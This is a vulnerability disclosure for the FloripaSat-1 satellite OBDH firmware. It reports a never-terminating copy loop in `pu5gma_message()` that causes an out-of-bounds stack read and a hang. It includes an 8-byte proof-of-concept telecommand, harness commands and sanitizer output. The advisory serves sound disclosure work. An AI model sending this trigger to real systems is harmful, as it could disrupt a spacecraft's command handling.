### Overview

- Vendor : SpaceLab, Universidade Federal de Santa Catarina
- Product : FloripaSat-1 OBDH firmware
- Version : 1.1.0, commit e24bf3e
- Vulnerability Class : Out-of-bounds Read (CWE-125)

### Description

A vulnerability was identified in `pu5gma_message()` in the FloripaSat-1 OBDH firmware (version 1.1.0, Production). The loop that copies the constant string `pwh` uses the nonzero constant `sizeof(pwh)-1` as its condition and never compares `i` with the array length. Command ID `0x2F` reaches this handler whenever the system is not in hibernation. The loop reads `pwh[16]` beyond the 16-byte array and continues advancing the 16-bit index instead of terminating. A single 8-byte command is sufficient; AddressSanitizer/UBSan reports the out-of-bounds read at `communications_task.c:1015`, and the uninstrumented process remains in the handler until the observation timeout.

### Vulnerability details

`obdh/firmware/src/communications_task.c:188-190` — command ID `0x2F` is dispatched directly to `pu5gma_message()`:

```c
case 0x2F:
    pu5gma_message(received_telecommand);

    break;
```

`obdh/firmware/src/communications_task.c:986-990` and `:1013-1018` — the hibernation check is the only early return, and the copy loop has a constant condition:

```c
void pu5gma_message(telecommand_t telecommand)
{
    if (read_current_operation_mode() == HIBERNATION_MODE) {
        return;
    }
```

```c
uint8_t pwh[] = "PU5GMA was here";
for(i=0; sizeof(pwh)-1; i++) {
    pkt_pl[i+1+7+7] = pwh[i];
}

ngham_TxPktGen(&ngham_packet, pkt_pl, 1+7+7+sizeof(pwh)-1);
```

`obdh/firmware/src/communications_task.c:992-1000` — the handler declares the packet buffers and the 16-bit loop index `i` at line 1000:

```c
    NGHam_TX_Packet ngham_packet;
    uint8_t ngham_pkt_str[95];
    uint16_t ngham_pkt_str_len;
    uint8_t pkt_pl[35];

    // Packet ID
    pkt_pl[0] = 0x1E;

    uint16_t i = 0;
```

The string has 15 visible characters plus its terminating NUL, so `sizeof(pwh)` is 16. The condition `sizeof(pwh)-1` is always 15. After the 15 valid character elements at indices 0 through 14 and the terminator at index 15, incrementing `i` makes the next iteration read `pwh[16]`. The index `i` was declared as `uint16_t` at `communications_task.c:1000`; it increments and wraps rather than reaching a loop bound.

The destination expression `pkt_pl[i+1+7+7]` is also unbounded, but the reported sanitizer stop occurs on the source read at `pwh[i]` before a separate destination-write report.

### PoC

Place the attached `poc/` contents in `harness_sequence/` beside `obdh/`, build the driver, and run from the source-tree root.

The complete 8-byte decoded command is:

```text
2f 50 55 34 35 47 4d 41
```

Deliver the attached hex line as one decoded uplink command to the communications task:

```bash
bash harness_sequence/build.sh
ASAN_OPTIONS=detect_leaks=0:halt_on_error=1 ./harness_sequence/harness_sequence_asan < harness_sequence/poc.hex
```

For the uninstrumented build, use a 3-second observation window:

```bash
timeout 3 ./harness_sequence/harness_sequence_plain < harness_sequence/poc.hex
```

### Observation

UBSan identifies the first out-of-range index, and AddressSanitizer confirms the read beyond `pwh`:

```text
INPUT k=0 len=8 id=0x2F
communications_task.c:1015:30: runtime error: index 16 out of bounds for type 'uint8_t [16]'
    #0 in pu5gma_message ../obdh/firmware/src/communications_task.c:1015
    #1 in communications_task ../obdh/firmware/src/communications_task.c:189
ERROR: AddressSanitizer: stack-buffer-overflow
READ of size 1
    #0 in pu5gma_message ../obdh/firmware/src/communications_task.c:1015
'pwh' (line 1013) <== Memory access at offset ... overflows this variable
SUMMARY: AddressSanitizer: stack-buffer-overflow ../obdh/firmware/src/communications_task.c:1015 in pu5gma_message
```

The uninstrumented run does not return within 3 seconds. Together with the constant nonzero loop condition and the absence of an index comparison, this confirms that the handler remains in the copy loop after the first out-of-bounds read.

The following captures show the actual replay and the diagnostic output described above.

![Out-of-bounds read in pu5gma_message](image/pu5gma_message_loop_bound/poc_20261221.png)

### References

- https://github.com/floripasat/obdh (FloripaSat-1 OBDH firmware, version 1.1.0)
